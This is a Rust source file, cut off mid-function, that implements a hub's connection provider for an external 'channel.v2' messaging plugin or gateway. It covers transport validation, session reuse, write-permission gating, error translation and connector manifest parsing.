//! [`ExtWs`]: the Hub's side of a `channel.v2` connection (local Hub-supervised plugin over Unix
//! Domain Socket or remote self-hosted gateway over WebSocket). One object implements every view:
//! [`ConnectionProvider`], [`ActAsUser`], [`ChannelAdapter`], [`MediaFetch`], [`HistoryRead`],
//! [`ProfileAdapter`], and [`crate::connector::ConnectorTools`].
//!
//! Every call reuses the connection's live [`WireChannelDriver`] when [`super::ExtWsHook`] is
//! running, or opens a short-lived `channel.v2` session for that call and closes it on drop.

use std::collections::HashMap;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use async_trait::async_trait;
use serde_json::{Value, json};
use steve_channel_api::{
    AccountMode, AssetId, AuthState, CHANNEL_PROFILE_ID, CapabilityGapReason, ChannelDriver,
    ChannelError, ChannelErrorCode, ChannelHello, ContentBlock, DeleteMessageReq, DisconnectReq,
    DisconnectRes, ErrorDetail, HistoryOrder, HistoryReq, IdempotencyKey, IdentityKeyKind,
    InlineNode, MediaDownloadReq, MemberListReq, MessageLocator, MessageSourceId,
    PlatformMessageId, PrincipalId, PrincipalKind, PrincipalRef, ProfileCallReq, ProfileLookupReq,
    RawJson, ReactionId, ReactionOp, ReactionReq, ReactionValue, RemoteSpaceId, RevokeStatus,
    SemanticReaction, SpaceKind as V2SpaceKind, ThreadId, ThreadTarget, TimestampMs, UpstreamState,
    WritePolicy,
};
use steve_channel_wire::{
    CFG_PLUGIN_ID, CFG_REVOKE_HINT, ChannelTransport, EndpointRefusal, FIELD_PIN, FIELD_SOCK,
    FIELD_TOKEN, FIELD_URL, WireChannelDriver, WireTiming, WsEndpoint, is_valid_bearer_token,
};
use steve_flow::AdapterError;
use steve_modules::accounts::connections::{
    AccountInfo, AuthKind, BlockScope, CapSpec, CapState, ConnCx, ConnectionProvider, FieldDef,
    FieldOut, Health, Integration, Owner, ProviderError, StartCx, UpstreamCredentialInfo,
    UpstreamRevoke, area_of, cap_state,
};
use steve_modules::vault::VaultError;

use super::wire::{self, Identity};
use super::{ADAPTER, BOT_ADAPTER, SYSTEM};
use crate::channel::{
    ActAsUser, ActTarget, ChannelAdapter, ChannelFeatures, InboundMessage, MemberInfo, MessageRef,
    OutContent, Profile, ProfileAdapter, ProfileAnswer, ProfileQuery, ReactionKind, SendKey, Sent,
    SpaceInfo,
};
use crate::connector::ProfileCallError;
use crate::drivers::BoundDriver;
use crate::history::HistoryRead;
use crate::inbound_v2;
use crate::media::{MediaError, MediaFetch};
use crate::outbound_v2::{self, OutboundAttribution, OutboundBody, OutboundIntent};

/// Credential form & Vault field keys.
pub const SOCK: &str = FIELD_SOCK;
pub const URL: &str = FIELD_URL;
pub const TOKEN: &str = FIELD_TOKEN;
pub const PIN: &str = FIELD_PIN;

/// `connections.config` keys that define the `ext_ws` wire transport ([`URL`], [`PIN`]).
pub const TRANSPORT_CONFIG_KEYS: &[&str] = &[URL, PIN];

/// `connections.config` keys populated by `verify` / reconnect.
pub const REALM: &str = "realm";
pub const ME: &str = "me";
pub const PLATFORM: &str = steve_modules::accounts::connections::PLATFORM_KEY;
pub const PLUGIN_ID: &str = CFG_PLUGIN_ID;
pub const CHANNEL_MESSAGING: &str = "channel_messaging";
pub const REVOKE_HINT: &str = CFG_REVOKE_HINT;
pub const SUPPORTS_REVOKE: &str = "supports_revoke";

/// Non-IM profile id for multi-domain workspace connector operations (`ops.manifest` / `ops.call`).
const WORKSPACE_OPS_PROFILE: &str = "workspace_ops.v1";
/// Maximum length accepted for connector manifest identifiers and capability/profile keys.
const MAX_MANIFEST_ID_LEN: usize = 64;
/// Idempotency deduplication window advertised for outbound `channel.v2` sends (24 hours).
const SEND_DEDUP_WINDOW_SECS: u64 = 24 * 3600;

/// Typed read/write classification for profile methods and capability keys (no suffix guessing).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ProfileAccess {
    Read,
    Write,
}

/// Explicit typed classification for known capability keys; unknown capabilities fail closed as
/// [`ProfileAccess::Write`].
fn capability_access(cap: &str) -> ProfileAccess {
    match cap {
        "cal.read" | "calendar.read" | "docs.read" | "sheets.read" | "tasks.read"
        | "approval.read" | "minutes.read" | "mail.read" | "directory.read" | "repo.read"
        | "channel.read" | "msg.receive" => ProfileAccess::Read,
        _ => ProfileAccess::Write,
    }
}

/// Explicit typed read/write table for declared profile RPC methods; unknown `(profile, method)`
/// pairs fail closed as [`ProfileAccess::Write`] so mutating methods can never bypass write gates.
fn profile_method_access(profile: &str, method: &str) -> ProfileAccess {
    match (profile, method) {
        (
            "calendar.v1",
            "cal.calendars.list"
            | "cal.events.changes"
            | "cal.events.list"
            | "cal.events.get"
            | "cal.events.instances"
            | "cal.freebusy"
            | "cal.freebusy.query"
            | "calendars.list",
        )
        | (WORKSPACE_OPS_PROFILE, "ops.manifest") => ProfileAccess::Read,
        _ => ProfileAccess::Write,
    }
}

/// Last service-reported policy, for display only. Authorization always checks the live session.
pub(crate) const WRITE_POLICY: &str = "write_policy";
pub(crate) const WRITE_POLICY_AT: &str = "write_policy_checked_at";

/// Upper bound on trying to revoke upstream credentials during local disconnect.
const REVOKE_TIMEOUT: Duration = Duration::from_secs(5);
/// Maximum UTF-8 byte length accepted for a manual revocation hint.
const MAX_MANUAL_HINT_BYTES: usize = 256;
/// Longest history window requested per `list_history` range (31 days).
const MAX_HISTORY_RANGE_MS: i64 = 31 * 24 * 3_600_000;
/// Maximum history pages fetched per explicit [`HistoryRead::read`] request.
const HISTORY_MAX_PAGES: usize = 10;
/// Default page limit requested per `list_history` call.
const HISTORY_PAGE_LIMIT: u32 = 50;
/// Maximum member pages fetched per [`ChannelAdapter::members`] request.
const MEMBER_MAX_PAGES: usize = 20;
/// Default page limit requested per `list_members` call.
const MEMBER_PAGE_LIMIT: u32 = 200;
/// Maximum profile IDs requested per `lookup_profiles` batch.
const PROFILE_BATCH_LIMIT: usize = 100;

fn lock<T>(m: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|e| e.into_inner())
}

/// Active live `channel.v2` wire session shared between [`ExtWsHook`] and [`ExtWs`] views.
pub(crate) struct LiveV2Session {
    pub(crate) driver: Arc<WireChannelDriver>,
    pub(crate) connector: Mutex<Option<crate::connector::Manifest>>,
}

impl LiveV2Session {
    pub(crate) fn new(
        driver: Arc<WireChannelDriver>,
        connector: Option<crate::connector::Manifest>,
    ) -> Self {
        Self {
            driver,
            connector: Mutex::new(connector),
        }
    }

    pub(crate) fn connector(&self) -> Option<crate::connector::Manifest> {
        lock(&self.connector).clone()
    }
}

/// Registry of active live `channel.v2` sessions by `connection_id`.
#[derive(Default)]
pub(crate) struct Registry {
    live: Mutex<HashMap<String, Arc<LiveV2Session>>>,
}

/// The external `channel.v2` channel provider (`ext_ws` / `ext_ws.bot`).
pub struct ExtWs {
    identity: Identity,
    fields: Vec<FieldDef>,
    pub(crate) timing: WireTiming,
    pub(crate) reg: Registry,
    drivers: std::sync::OnceLock<crate::drivers::DriverRegistry>,
}

impl Default for ExtWs {
    fn default() -> Self {
        Self::new()
    }
}

/// Why opening a `channel.v2` wire session failed (for [`super::ExtWsHook`] backoff decisions).
#[derive(Debug)]
pub(crate) enum OpenFail {
    Auth(ProviderError),
    Fatal(ProviderError),
    Transient(ProviderError),
}

impl OpenFail {
    pub(crate) fn into_provider(self) -> ProviderError {
        match self {
            Self::Auth(e) | Self::Fatal(e) | Self::Transient(e) => e,
        }
    }
}

/// A borrowed `channel.v2` driver for one RPC; an ephemeral one is closed on drop.
struct Use {
    driver: Arc<WireChannelDriver>,
    connector: Option<crate::connector::Manifest>,
    own: bool,
}

impl Drop for Use {
    fn drop(&mut self) {
        if self.own {
            self.driver.close();
        }
    }
}

impl ExtWs {
    pub fn new() -> Self {
        Self::with_timing(WireTiming::default())
    }

    pub fn bot() -> Self {
        Self::bot_with_timing(WireTiming::default())
    }

    pub fn bot_with_timing(timing: WireTiming) -> Self {
        Self {
            identity: Identity::Bot,
            ..Self::with_timing(timing)
        }
    }

    pub fn with_timing(timing: WireTiming) -> Self {
        Self {
            identity: Identity::Self_,
            fields: vec![
                FieldDef::plain(URL, "渠道服务地址")
                    .with_hint("wss://…；明文 ws:// 只允许 127.0.0.1 或 ::1"),
                FieldDef::secret(TOKEN, "访问令牌"),
                FieldDef::plain(PIN, "证书指纹")
                    .optional()
                    .with_hint("自签名证书时填 sha256:<64 位十六进制>"),
            ],
            timing,
            reg: Registry::default(),
            drivers: std::sync::OnceLock::new(),
        }
    }

    pub fn adapter(&self) -> &'static str {
        match self.identity {
            Identity::Self_ => ADAPTER,
            Identity::Bot => BOT_ADAPTER,
        }
    }

    fn require_identity(&self, identity: Identity) -> Result<(), ProviderError> {
        if self.identity == identity {
            Ok(())
        } else {
            Err(ProviderError::Auth(
                "channel service identity differs from the selected connection kind".into(),
            ))
        }
    }

    fn require_account_mode(&self, mode: AccountMode) -> Result<(), ProviderError> {
        self.require_identity(Identity::from_account_mode(mode))
    }

    /// Registers or clears the feed's live `channel.v2` session for `conn`.
    pub(crate) fn set_live(&self, conn: &str, s: Option<Arc<LiveV2Session>>) {
        let mut live = lock(&self.reg.live);
        match s {
            Some(s) => {
                live.insert(conn.to_string(), s);
            }
            None => {
                live.remove(conn);
            }
        }
    }

    fn live(&self, conn: &str) -> Option<Arc<LiveV2Session>> {
        lock(&self.reg.live)
            .get(conn)
            .filter(|s| !s.driver.is_closed())
            .cloned()
    }

    /// Resolves and validates the [`ChannelTransport`] for connection `cx`.
    ///
    /// - Remote WebSocket gateway: `config.url` (validated with host guard + optional `config.pin`)
    ///   plus Vault secret `token`.
    /// - Local Hub-supervised plugin: no `config.url`; Vault secret `socket_path` (which can only
    ///   be stored by in-process `steve-hub::plugins::connect`, never via HTTP `POST /api/connections`).
    pub(crate) async fn transport_of(
        &self,
        cx: &ConnCx,
    ) -> Result<ChannelTransport, ProviderError> {
        if let Some(url) = cx.config_str(URL).map(str::trim).filter(|u| !u.is_empty()) {
            let endpoint = WsEndpoint::parse(url, cx.config_str(PIN))
                .map_err(|r| ProviderError::Rejected(refusal_message(r)))?;
            endpoint
                .check_host_guard()
                .map_err(|r| ProviderError::Rejected(refusal_message(r)))?;
            let token = cx.secret(TOKEN).await?;
            if !is_valid_bearer_token(&token) {
                return Err(ProviderError::Rejected(refusal_message(
                    EndpointRefusal::Token,
                )));
            }
            Ok(ChannelTransport::WebSocket { endpoint, token })
        } else {
            #[cfg(unix)]
            {
                let sock = cx.secret(SOCK).await?;
                ChannelTransport::unix(sock.as_str()).map_err(map_channel_err)
            }
            #[cfg(not(unix))]
            {
                Err(ProviderError::Unsupported)
            }
        }
    }

    /// Opens a fresh `channel.v2` wire session for `cx` and verifies that `AccountMode` matches
    /// this provider's declared identity (`Self_` vs `Bot`).
    pub(crate) async fn open(&self, cx: &ConnCx) -> Result<Arc<WireChannelDriver>, OpenFail> {
        let transport = self.transport_of(cx).await.map_err(classify_provider_err)?;
        let plugin_label = cx
            .config_str(PLUGIN_ID)
            .filter(|id| wire::valid_plugin_id(id))
            .unwrap_or_else(|| self.adapter())
            .to_owned();
        let enabled_caps: Vec<steve_channel_api::CapabilityKey> = {
            let hub_caps = cx
                .connections()
                .modules()
                .store
                .read(|r| {
                    Ok::<_, steve_store::StoreError>(
                        steve_store::Connections(r)
                            .get(cx.id())?
                            .map(|row| row.caps)
                            .unwrap_or_default(),
                    )
                })
                .unwrap_or_default();
            crate::v2_session::enabled_capabilities_from_connection_caps(&hub_caps)
                .into_iter()
                .collect()
        };
        let driver = WireChannelDriver::connect_with_capabilities(
            &transport,
            plugin_label,
            enabled_caps,
            self.timing,
        )
        .await
        .map_err(classify_open_channel_err)?;
        let hello = driver.handshake();
        if let Err(e) = self.require_account_mode(hello.account_mode) {
            driver.close();
            return Err(OpenFail::Auth(e));
        }
        Ok(Arc::new(driver))
    }

    /// Returns the feed's live driver, or dials an ephemeral one after checking identity stability.
    async fn session(&self, cx: &ConnCx) -> Result<Use, ProviderError> {
        if let Some(live) = self.live(cx.id()) {
            return Ok(Use {
                driver: live.driver.clone(),
                connector: live.connector(),
                own: false,
            });
        }
        let driver = self.open(cx).await.map_err(OpenFail::into_provider)?;
        let hello = driver.handshake().clone();
        if let Err(e) = same_identity(cx.config(), &hello) {
            driver.close();
            return Err(e);
        }
        Self::remember_write_policy_if_ready(cx, hello.auth_state, hello.write_policy).await;
        super::feed::lift_connection_refusals_in_store(
            &cx.connections().modules().store,
            cx.id(),
            hello.auth_state,
            hello.write_policy,
        );
        Ok(Use {
            driver,
            connector: None,
            own: true,
        })
    }

    /// All outbound writes (sending, reactions, recall, and write connector ops) share the
    /// account's Hub write capability switch (`msg.send` for Bot, `msg.send_as_user` for Self).
    /// Re-reads the live row every time.
    fn hub_writable(&self, cx: &ConnCx) -> Result<(), ProviderError> {
        cx.connections()
            .cx_for(cx.ws(), cx.id(), Some(self.write_gate_cap()))
            .map_err(|e| ProviderError::Rejected(format!("Hub: {e}")))?;
        Ok(())
    }

    pub(crate) async fn remember_write_policy(cx: &ConnCx, policy: WritePolicy) {
        let val = Value::from(write_policy_name(policy));
        let at = cx.connections().modules().clock.now();
        cx.connections()
            .update_config(cx.ws(), cx.id(), move |c| {
                if c.get(WRITE_POLICY) == Some(&val) {
                    return false;
                }
                c[WRITE_POLICY] = val;
                c[WRITE_POLICY_AT] = at.into();
                true
            })
            .await;
    }

    /// Persists `write_policy` only when `auth_state == AuthState::Ready`, so degraded / offline
    /// cached-identity handshakes (`Degraded` + `Restricted`) or unauthenticated states never
    /// overwrite an authoritative `"forbidden"` (or `"allowed"`) policy.
    pub(crate) async fn remember_write_policy_if_ready(
        cx: &ConnCx,
        auth_state: AuthState,
        policy: WritePolicy,
    ) {
        if auth_state != AuthState::Ready {
            tracing::debug!(
                conn = %cx.id(),
                auth_state = ?auth_state,
                policy = write_policy_name(policy),
                "ext_ws: skipping persisted write_policy update while auth_state is not ready"
            );
            return;
        }
        Self::remember_write_policy(cx, policy).await;
    }

    /// Runtime write capability code gating non-read-only connector operations.
    fn write_gate_cap(&self) -> &'static str {
        match self.identity {
            Identity::Self_ => "msg.send_as_user",
            Identity::Bot => "msg.send",
        }
    }
}

pub(crate) const fn write_policy_name(p: WritePolicy) -> &'static str {
    match p {
        WritePolicy::Allowed => "allowed",
        WritePolicy::Restricted => "restricted",
        WritePolicy::Forbidden => "forbidden",
    }
}

fn refusal_message(r: EndpointRefusal) -> String {
    match r {
        EndpointRefusal::Scheme => steve_i18n::t!("channels.ext_ws.url_scheme"),
        EndpointRefusal::Shape => {
            steve_i18n::t!("channels.ext_ws.url_shape", why = "invalid URL")
        }
        EndpointRefusal::Query => steve_i18n::t!("channels.ext_ws.url_query"),
        EndpointRefusal::PlainNotLoopback => steve_i18n::t!("channels.ext_ws.url_plain"),
        EndpointRefusal::Pin => steve_i18n::t!("channels.ext_ws.pin"),
        EndpointRefusal::Token => steve_i18n::t!("channels.ext_ws.token_shape"),
        EndpointRefusal::HostForbidden => steve_i18n::t!(
            "channels.ext_ws.refused",
            detail = "host forbidden by STEVE_FORBID_REAL_HOSTS"
        ),
    }
}

fn classify_provider_err(e: ProviderError) -> OpenFail {
    match e {
        e @ ProviderError::Auth(_) => OpenFail::Auth(e),
        e @ (ProviderError::Transient(_) | ProviderError::Deferred(_)) => OpenFail::Transient(e),
        e => OpenFail::Fatal(e),
    }
}

fn classify_open_channel_err(err: ChannelError) -> OpenFail {
    match err.code {
        ChannelErrorCode::AuthRevoked
        | ChannelErrorCode::AuthExpired
        | ChannelErrorCode::AccountChanged => OpenFail::Auth(map_channel_err(err)),
        ChannelErrorCode::UnsupportedVersion
        | ChannelErrorCode::InvalidRequest
        | ChannelErrorCode::CapabilityUnsupported => OpenFail::Fatal(map_channel_err(err)),
        _ => OpenFail::Transient(map_channel_err(err)),
    }
}

/// Translates a typed `channel.v2` [`ChannelError`] into a Hub [`ProviderError`].
pub(crate) fn map_channel_err(err: ChannelError) -> ProviderError {
    match err.code {
        ChannelErrorCode::AuthRevoked | ChannelErrorCode::AuthExpired => {
            ProviderError::Auth(steve_i18n::t!("channels.ext_ws.unauthorized"))
        }
        ChannelErrorCode::AccountChanged => {
            ProviderError::Auth(steve_i18n::t!("channels.ext_ws.account_changed"))
        }
        ChannelErrorCode::SessionLocked => {
            ProviderError::Rejected(steve_i18n::t!("channels.ext_ws.session_locked"))
        }
        ChannelErrorCode::UnsupportedVersion => {
            let detail = match &err.detail {
                ErrorDetail::UnsupportedVersion { supported } => supported
                    .iter()
                    .map(u32::to_string)
                    .collect::<Vec<_>>()
                    .join(", "),
                _ => err.to_string(),
            };
            ProviderError::Rejected(steve_i18n::t!("channels.ext_ws.version", detail = detail))
        }
        ChannelErrorCode::CapabilityUnsupported => ProviderError::Unsupported,
        ChannelErrorCode::WriteForbidden => ProviderError::Blocked(
            BlockScope::Connection,
            format!(
                "{} [ext_ws write_forbidden (-32006)]",
                steve_i18n::t!("channels.ext_ws.read_only")
            ),
        ),
        ChannelErrorCode::TargetForbidden => ProviderError::Blocked(
            BlockScope::Target,
            format!(
                "{} [ext_ws target_forbidden (-32016)]",
                steve_i18n::t!("channels.ext_ws.target_forbidden")
            ),
        ),
        ChannelErrorCode::ContentTooLarge => {
            ProviderError::Rejected(steve_i18n::t!("channels.ext_ws.too_large"))
        }
        ChannelErrorCode::InvalidRequest
        | ChannelErrorCode::MessageNotFound
        | ChannelErrorCode::MessageNotEditable
        | ChannelErrorCode::SpaceNotFound
        | ChannelErrorCode::ThreadNotFound
        | ChannelErrorCode::NotSpaceMember
        | ChannelErrorCode::SpaceArchived
        | ChannelErrorCode::AttachmentInvalid
        | ChannelErrorCode::UnsupportedContent
        | ChannelErrorCode::IdempotencyConflict
        | ChannelErrorCode::PermissionDenied
        | ChannelErrorCode::CallbackDeadlineMissed => ProviderError::Rejected(steve_i18n::t!(
            "channels.ext_ws.refused",
            detail = err.to_string()
        )),
        ChannelErrorCode::RateLimited
        | ChannelErrorCode::UpstreamUnavailable
        | ChannelErrorCode::NetworkTimeout
        | ChannelErrorCode::CursorUnknown
        | ChannelErrorCode::CursorTooOld
        | ChannelErrorCode::NotReady
        | ChannelErrorCode::InternalError => ProviderError::Transient(steve_i18n::t!(
            "channels.ext_ws.unavailable",
            detail = err.to_string()
        )),
    }
}

/// Write-specific translation: `PermissionDenied` on a write blocks further connection writes
/// until re-enabled, matching Hub's write-block contract.
fn map_write_err(err: ChannelError) -> ProviderError {
    if err.code == ChannelErrorCode::PermissionDenied {
        return ProviderError::Blocked(
            BlockScope::Connection,
            format!(
                "{} [ext_ws forbidden (-32009)]",
                steve_i18n::t!("channels.ext_ws.refused", detail = err.to_string())
            ),
        );
    }
    map_channel_err(err)
}

/// Translates a Hub-local [`outbound_v2::WriteGateDenial`] into a [`ProviderError`] without
/// impersonating an external channel `-32006` (`WriteForbidden`) or triggering a 24h
/// connection-wide [`ProviderError::Blocked`] cache entry.
pub(crate) fn map_write_gate_denial(denial: outbound_v2::WriteGateDenial) -> ProviderError {
    use outbound_v2::WriteGateReason;

    let msg = denial.user_message();
    match denial.reason {
        WriteGateReason::AuthNotReady => match denial.auth_state {
            Some(AuthState::Degraded) => ProviderError::Deferred(msg),
            Some(AuthState::Locked) => ProviderError::Rejected(msg),
            Some(AuthState::AuthRequired | AuthState::Ready) | None => ProviderError::Auth(msg),
        },
        WriteGateReason::StoreError => ProviderError::Deferred(msg),
        WriteGateReason::ConnectionMismatch
        | WriteGateReason::ModeMismatch
        | WriteGateReason::LockedModeMismatch
        | WriteGateReason::RealmMismatch
        | WriteGateReason::PrincipalMismatch
        | WriteGateReason::AccountHandleMismatch => ProviderError::Auth(msg),
        WriteGateReason::WritePolicyForbidden
        | WriteGateReason::ConfigWritePolicyForbidden
        | WriteGateReason::ConnectionMissing
        | WriteGateReason::BotModeRequired
        | WriteGateReason::DelegatedModeRequired
        | WriteGateReason::MissingCap
        | WriteGateReason::SpaceNotFound
        | WriteGateReason::SpaceInactive
        | WriteGateReason::WriteBlocked
        | WriteGateReason::SpaceAttentionBlocked
        | WriteGateReason::SpaceAttentionQuiet
        | WriteGateReason::SpaceMuted
        | WriteGateReason::ReplyAsYouOff
        | WriteGateReason::ReplyAsYouRecord
        | WriteGateReason::LiveTurnNonPrivateAudience
        | WriteGateReason::DisclosureBlocked => ProviderError::Rejected(msg),
    }
}

fn check_writable(hello: &ChannelHello) -> Result<(), ProviderError> {
    match hello.auth_state {
        AuthState::Ready => {}
        AuthState::AuthRequired => {
            return Err(ProviderError::Auth(steve_i18n::t!(
                "channels.ext_ws.unauthorized"
            )));
        }
        AuthState::Locked => {
            return Err(ProviderError::Rejected(steve_i18n::t!(
                "channels.ext_ws.session_locked"
            )));
        }
        AuthState::Degraded => {
            return Err(ProviderError::Deferred(steve_i18n::t!(
                "channels.ext_ws.session_degraded"
            )));
        }
    }
    if hello.write_policy == WritePolicy::Forbidden {
        return Err(ProviderError::Blocked(
            BlockScope::Connection,
            format!(
                "{} [ext_ws session.write_policy=forbidden]",
                steve_i18n::t!("channels.ext_ws.read_only")
            ),
        ));
    }
    Ok(())
}

/// Checks that the live `ChannelHello` still belongs to the same realm, identity mode, and
/// `self_principal.id` recorded in `connections.config` at connect time.
pub(crate) fn same_identity(config: &Value, hello: &ChannelHello) -> Result<(), ProviderError> {
    let expected_identity = Identity::parse(config.get("identity")).ok();
    let expected_realm = config.get(REALM).and_then(Value::as_str);
    let expected_me = config.get(ME).and_then(Value::as_str);
    let actual_identity = Identity::from_account_mode(hello.account_mode);
    let same = expected_identity == Some(actual_identity)
        && expected_realm.is_none_or(|r| r == hello.realm.as_str())
        && expected_me.is_none_or(|m| m == hello.self_principal.id.as_str());
    if same {
        Ok(())
    } else {
        Err(ProviderError::Auth(steve_i18n::t!(
            "channels.ext_ws.account_changed"
        )))
    }
}

pub(crate) fn account_handle(hello: &ChannelHello) -> String {
    format!(
        "{}:id:{}",
        hello.realm.as_str(),
        hello.self_principal.id.as_str()
    )
}

fn strip_realm_principal(realm: &str, handle: &str) -> Option<PrincipalId> {
    let prefix = format!("{realm}:id:");
    if let Some(id) = handle.strip_prefix(&prefix) {
        return (!id.is_empty()).then(|| PrincipalId::from(id));
    }
    // Accept bare principal ids only when they carry no realm prefix.
    if !handle.is_empty() && !handle.contains(':') {
        return Some(PrincipalId::from(handle));
    }
    None
}

fn principal_kind_from_account(raw: &str) -> PrincipalKind {
    match raw {
        "bot" | "app_bot" => PrincipalKind::Bot,
        "external_guest" => PrincipalKind::ExternalGuest,
        "system" => PrincipalKind::System,
        _ => PrincipalKind::Human,
    }
}

/// Resolves a peer mention target into a [`PrincipalRef`] whose `display_name` is either a real
/// human-readable name or `None` (never an empty string or raw `realm:id:...` handle).
fn resolve_mention_principal(
    store: &steve_store::Store,
    ws: &str,
    realm: &str,
    raw_handle: &str,
    id: PrincipalId,
) -> PrincipalRef {
    let qualified = format!("{realm}:id:{}", id.as_str());
    let clean_name = |raw: &str| -> Option<String> {
        let trimmed = raw.trim();
        (!trimmed.is_empty()
            && trimmed != raw_handle
            && trimmed != id.as_str()
            && trimmed != qualified)
            .then(|| trimmed.to_owned())
    };
    let mut kind = PrincipalKind::Human;
    let mut resolved_name = None;

    if let Ok(Some((acc_kind, name))) = store.read(|r| -> steve_store::Result<_> {
        let acc_id = match steve_store::accounts::by_any_handle(r, ws, raw_handle)? {
            Some(found) => Some(found),
            None if raw_handle != qualified => {
                steve_store::accounts::by_any_handle(r, ws, &qualified)?
            }
            None => None,
        };
        let Some(acc_id) = acc_id else {
            return Ok(None);
        };
        let Some(acc) = steve_store::Accounts(r).get(&acc_id)? else {
            return Ok(None);
        };
        let name = clean_name(&acc.display_name)
            .or_else(|| clean_name(&acc.handle_display))
            .or_else(|| {
                steve_store::parties::names(r, &[acc.party_id.as_str()])
                    .ok()
                    .and_then(|rows| rows.into_iter().next().and_then(|(_, n)| clean_name(&n)))
            });
        Ok(Some((acc.kind, name)))
    }) {
        kind = principal_kind_from_account(&acc_kind);
        resolved_name = name;
    }

    PrincipalRef {
        id,
        kind,
        display_name: resolved_name,
        name_source: None,
        avatar_url: None,
        avatar_asset_id: None,
        is_external: false,
        cross_app_keys: Vec::new(),
    }
}

/// Whether `hello` advertises IM messaging (not solely non-IM connector profiles).
pub(crate) fn hello_has_messaging(hello: &ChannelHello) -> bool {
    let has_non_im_profile = hello.profiles.iter().any(|p| p.id != CHANNEL_PROFILE_ID);
    if !has_non_im_profile {
        return true;
    }
    let c = &hello.capabilities;
    c.history.is_usable()
        || c.rich_text.is_usable()
        || c.attachments.is_usable()
        || c.threads.is_usable()
        || c.reply_quote.is_usable()
        || c.cards.is_usable()
        || c.editing.is_usable()
        || c.deletion.is_usable()
        || c.reactions.is_usable()
        || c.live_turn.is_usable()
}

fn sanitize_manifest_id(raw: &str) -> String {
    let mut out: String = raw
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '_' | '-') {
                c
            } else {
                '_'
            }
        })
        .take(MAX_MANIFEST_ID_LEN)
        .collect();
    if out.is_empty() {
        out.push_str("channel_v2");
    }
    out
}

fn key_ok(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= MAX_MANIFEST_ID_LEN
        && s.bytes()
            .all(|c| c.is_ascii_alphanumeric() || b"._-".contains(&c))
}

fn non_im_profiles(hello: &ChannelHello) -> Vec<crate::connector::Profile> {
    let mut out = Vec::new();
    for decl in &hello.profiles {
        if decl.id == CHANNEL_PROFILE_ID || decl.id == WORKSPACE_OPS_PROFILE || !key_ok(&decl.id) {
            continue;
        }
        let mut caps = Vec::new();
        let mut features = Vec::new();
        for item in &decl.capabilities {
            if !key_ok(item) {
                continue;
            }
            if steve_modules::accounts::connections::CAPS.contains(&item.as_str())
                || area_of(item).is_some()
            {
                if !caps.contains(item) {
                    caps.push(item.clone());
                }
            } else if !features.contains(item) {
                features.push(item.clone());
            }
        }
        if decl.id == "calendar.v1" && caps.is_empty() {
            caps.push("cal.read".to_owned());
        }
        out.push(crate::connector::Profile {
            id: decl.id.clone(),
            caps,
            features,
        });
    }
    out
}

/// Builds a validated [`crate::connector::Manifest`] from `hello.profiles` (and `ops.manifest`
/// when `workspace_ops.v1` is advertised). Returns `Ok(None)` for pure messaging plugins.
pub(crate) async fn fetch_connector_manifest(
    driver: &WireChannelDriver,
    hello: &ChannelHello,
) -> Result<Option<crate::connector::Manifest>, String> {
    let mut profiles = non_im_profiles(hello);
    let mut operations = Vec::new();
    let mut events = Vec::new();
    let mut id = sanitize_manifest_id(hello.plugin_id.as_str());

    let has_workspace_ops = hello.profiles.iter().any(|p| p.id == WORKSPACE_OPS_PROFILE);
    if has_workspace_ops {
        let req = ProfileCallReq {
            profile: WORKSPACE_OPS_PROFILE.to_owned(),
            method: "ops.manifest".to_owned(),
            arguments: RawJson::from_str("{}").expect("valid static json"),
        };
        let res = driver
            .profile_call(req)
            .await
            .map_err(|e| format!("workspace_ops.v1 ops.manifest failed: {e}"))?;
        let val: Value = serde_json::to_value(&res.result)
            .map_err(|e| format!("invalid ops.manifest JSON: {e}"))?;
        if let Some(custom_id) = val
            .get("id")
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
        {
            id = sanitize_manifest_id(custom_id);
        }
        if let Some(ops) = val.get("operations").and_then(Value::as_array) {
            operations = ops.clone();
        }
        if let Some(evs) = val.get("events").and_then(Value::as_array) {
            events = evs.clone();
        }
        if let Some(extra_profs) = val.get("profiles").and_then(Value::as_array) {
            for p in extra_profs {
                if let Ok(parsed) = serde_json::from_value::<crate::connector::Profile>(p.clone())
                    && !profiles.iter().any(|existing| existing.id == parsed.id)
                {
                    profiles.push(parsed);
                }
            }
        }
    }

    if profiles.is_empty() && operations.is_empty() {
        return Ok(None);
    }

    let raw = json!({
        "version": 2,
        "id": id,
        "operations": operations,
        "events": events,
        "profiles": profiles,
    });
    crate::connector::Manifest::parse(&raw).map(Some)
}

fn resource_area(resource: &str) -> Option<&'static str> {
    match resource.to_ascii_lowercase().as_str() {
        "document" | "doc" | "docs" | "wiki" | "drive" | "file" | "knowledge" => Some("docs"),
        "sheet" | "sheets" | "spreadsheet" | "bitable" | "base" => Some("sheets"),
        "calendar" | "event" | "events" => Some("calendar"),
        "task" | "tasks" | "issue" | "issues" | "todo" => Some("tasks"),
        "approval" | "approvals" => Some("approval"),
        "minutes" | "meeting" | "meetings" | "okr" => Some("minutes"),
        "mail" | "email" | "mailbox" => Some("mail"),
        "contact" | "contacts" | "directory" | "user" | "person" | "team" | "department"
        | "org" => Some("directory"),
        "repo" | "repository" | "pull_request" => Some("repo"),
        "chat" | "message" | "channel" => Some("channel"),
        _ => None,
    }
}

fn connector_cap_specs(manifest: &crate::connector::Manifest, identity: Identity) -> Vec<CapSpec> {
    let mut specs: Vec<CapSpec> = Vec::new();
    let mut push_cap = |area: &str, cap: &str| {
        if let Some(existing) = specs.iter_mut().find(|s| s.area == area) {
            if !existing.caps.iter().any(|c| c == cap) {
                existing.caps.push(cap.to_string());
            }
        } else {
            specs.push(CapSpec::supported(area, &[cap]));
        }
    };
    for profile in &manifest.profiles {
        if profile.id == "calendar.v1" {
            let caps: Vec<&str> = if profile.caps.is_empty() {
                vec!["cal.read"]
            } else {
                profile.caps.iter().map(String::as_str).collect()
            };
            for cap in caps {
                push_cap("calendar", cap);
            }
            continue;
        }
        for cap in &profile.caps {
            if let Some(area) = area_of(cap) {
                push_cap(area, cap);
            }
        }
    }
    for op in &manifest.operations {
        if identity == Identity::Bot && op.as_you() {
            continue;
        }
        let Some(resources) = op.annotations["steve"]["resources"].as_array() else {
            continue;
        };
        let suffix = if op.read_only() { "read" } else { "write" };
        for r in resources.iter().filter_map(Value::as_str) {
